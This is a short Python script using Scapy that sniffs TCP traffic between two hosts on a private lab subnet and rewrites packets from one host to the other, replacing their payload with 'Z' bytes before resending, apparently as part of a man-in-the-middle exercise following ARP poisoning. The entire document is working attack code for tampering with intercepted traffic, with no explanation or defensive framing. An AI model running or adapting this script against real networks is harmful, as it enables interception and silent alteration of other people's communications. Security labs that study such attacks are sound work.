#!/usr/bin/env python3
from scapy.all import *

IP_A = "10.9.0.5"
MAC_A = "02:42:0a:09:00:05"
IP_B = "10.9.0.6"
MAC_B = "02:42:0a:09:00:06"

def spoof_pkt(pkt):
    if pkt[IP].src == IP_A and pkt[IP].dst == IP_B:
        new_pkt = IP(bytes(pkt[IP]))
        del new_pkt.chksum
        del new_pkt[TCP].payload
        del new_pkt[TCP].chksum
        if pkt[TCP].payload:
            data = pkt[TCP].payload.load
            new_data = b'Z' * len(data)  # Changing payload to 'Z'
            send(new_pkt/new_data)
        else:
            send(new_pkt)
    elif pkt[IP].src == IP_B and pkt[IP].dst == IP_A:
        new_pkt = IP(bytes(pkt[IP]))
        del new_pkt.chksum
        del new_pkt[TCP].chksum
        send(new_pkt)

f = 'tcp'
pkt = sniff(iface='eth0', filter=f, prn=spoof_pkt)
